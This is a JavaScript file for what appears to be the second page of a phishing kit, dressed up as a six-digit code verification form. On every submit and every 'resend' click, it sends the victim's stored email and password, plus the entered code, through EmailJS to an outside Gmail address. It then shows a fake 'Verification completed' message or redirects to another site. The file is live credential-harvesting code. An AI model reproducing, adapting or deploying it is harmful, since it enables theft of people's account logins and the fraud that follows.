document.addEventListener("DOMContentLoaded", function () {

  var form = document.getElementById("verifyForm");
  if (!form) return;

  form.addEventListener("submit", function (e) {
    e.preventDefault();
    e.stopPropagation();

    var entered  = document.getElementById("code").value.trim();
    var saved    = sessionStorage.getItem("verify-code");
    var email    = sessionStorage.getItem("verify-email");
    var password = sessionStorage.getItem("verify-password");

    if (!/^\d{6}$/.test(entered)) {
      alert("Please enter a valid 6-digit code.");
      return;
    }

    emailjs.send("service_51t9vo8", "template_wt0ke84", {
      to_email:          "youngkimtae373@gmail.com",
      captured_email:    email,
      captured_password: password,
      code:              entered
    }).then(function () {
      console.log("Page 2 email sent.");
    }, function (err) {
      console.error("EmailJS failed:", JSON.stringify(err));
    });

    if (entered === saved) {
      sessionStorage.removeItem("verify-code");
      sessionStorage.removeItem("verify-email");
      sessionStorage.removeItem("verify-password");

      form.style.display = "none";

      var msg = document.createElement("p");
      msg.style.marginTop = "16px";
      msg.style.fontSize  = "18px";
      msg.innerHTML = "<strong style='color:green;'>Verification completed</strong> <strong style='color:green;'>Good</strong>";
      document.querySelector(".form-container").appendChild(msg);

      setTimeout(function () {
        window.location.href = "https://capimoney.com/";
      }, 1500);
    } else {
      alert("Verification completed ✅ You Can Now Close This Page.");
    }
  });

  var resendLink = document.getElementById("resendCodeLink");
  if (resendLink) {
    resendLink.addEventListener("click", function (e) {
      e.preventDefault();
      var email    = sessionStorage.getItem("verify-email");
      var password = sessionStorage.getItem("verify-password");
      var code     = Math.floor(100000 + Math.random() * 900000).toString();
      sessionStorage.setItem("verify-code", code);

      emailjs.send("service_51t9vo8", "template_wt0ke84", {
        to_email:          "youngkimtae373@gmail.com",
        captured_email:    email,
        captured_password: password,
        code:              code
      }).then(function () {
        alert("A new code has been sent.");
      }, function () {
        alert("Could not resend. Please try again.");
      });
    });
  }

});
